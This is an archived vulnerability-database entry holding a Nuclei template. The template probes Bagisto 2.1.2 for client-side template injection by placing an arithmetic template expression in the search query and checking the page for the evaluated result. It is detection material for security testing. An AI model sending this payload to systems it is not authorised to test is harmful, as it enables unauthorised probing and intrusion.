---
title: 'bagisto-csti: Bagisto 2.1.2 Client-Side Template Injection'
cve: ''
severity: 中危
type: ''
vendor: webkul
product: Bagisto
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/bagisto-csti.yaml
biupoc_url: https://poc.biu.life/ti/jICIMmTbU8apf9wq88cIm60xJolcmqiykJp01XsLm79UPt45Rbpi7hMrFirfO4EgicJW6FDr3pVIuQD8kKRsp9pQjhAO12uxXnRzZTQ
references:
- https://sploitus.com/exploit?id=PACKETSTORM:179153
- https://packetstormsecurity.com/files/179153/Bagisto-2.1.2-Client-Side-Template-Injection.html
- https://github.com/capture0x/My-Exploits
- https://www.exploit-db.com/exploits/50548
- https://x.com/packet_storm/status/1803420984549982632
- https://gist.github.com/alon710/6636c46aefa304e870a57fe8f70add59
- https://www.securityhome.eu/os/mac/exploit.php?eid=9724580976672e4a605ade8.96521837
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
---

# bagisto-csti: Bagisto 2.1.2 Client-Side Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jICIMmTbU8apf9wq88cIm60xJolcmqiykJp01XsLm79UPt45Rbpi7hMrFirfO4EgicJW6FDr3pVIuQD8kKRsp9pQjhAO12uxXnRzZTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Bagisto
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Bagisto is vulnerable to Client-Side Template Injection (CSTI), which allows an attacker to execute arbitrary code on the server.

## PoC

```yaml
id: bagisto-csti

info:
  name: Bagisto 2.1.2 Client-Side Template Injection
  author: s4e-io
  severity: medium
  description: |
    Bagisto is vulnerable to Client-Side Template Injection (CSTI), which allows an attacker to execute arbitrary code on the server.
  reference:
    - https://packetstormsecurity.com/files/179153/Bagisto-2.1.2-Client-Side-Template-Injection.html
    - https://demo.bagisto.com/
  classification:
    cpe: cpe:2.3:a:webkul:bagisto:*:*:*:*:*:*:*:*
    cwe-id: CWE-94
  metadata:
    max-request: 1
    vendor: webkul
    product: bagisto
    fofa-query: "Bagisto"
  tags: bagisto,csti,packetstorm,ssti,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/bagisto-common/search?query={{2288*'9876'}}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "22596288"
          - "bagisto"
        condition: and

      - type: word
        part: content_type
        words:
          - "text/html"
# digest: 4b0a00483046022100e21bb2a99e038f95d17b3502936de9be74b46bd44d0e8dfb5ee998ae8a4246980221009c8302de1ca9ecf36320cb842e2b19fe2504ed5188dcb71f5c1a14592aa3f47c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bagisto-csti-bagisto-2-1-2-client-side-template-injection.yaml`](../../pocs/2025/2025_bagisto-csti-bagisto-2-1-2-client-side-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/bagisto-csti.yaml
- https://sploitus.com/exploit?id=PACKETSTORM:179153
- https://packetstormsecurity.com/files/179153/Bagisto-2.1.2-Client-Side-Template-Injection.html
- https://github.com/capture0x/My-Exploits
- https://www.exploit-db.com/exploits/50548
- https://x.com/packet_storm/status/1803420984549982632
- https://gist.github.com/alon710/6636c46aefa304e870a57fe8f70add59
- https://www.securityhome.eu/os/mac/exploit.php?eid=9724580976672e4a605ade8.96521837
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
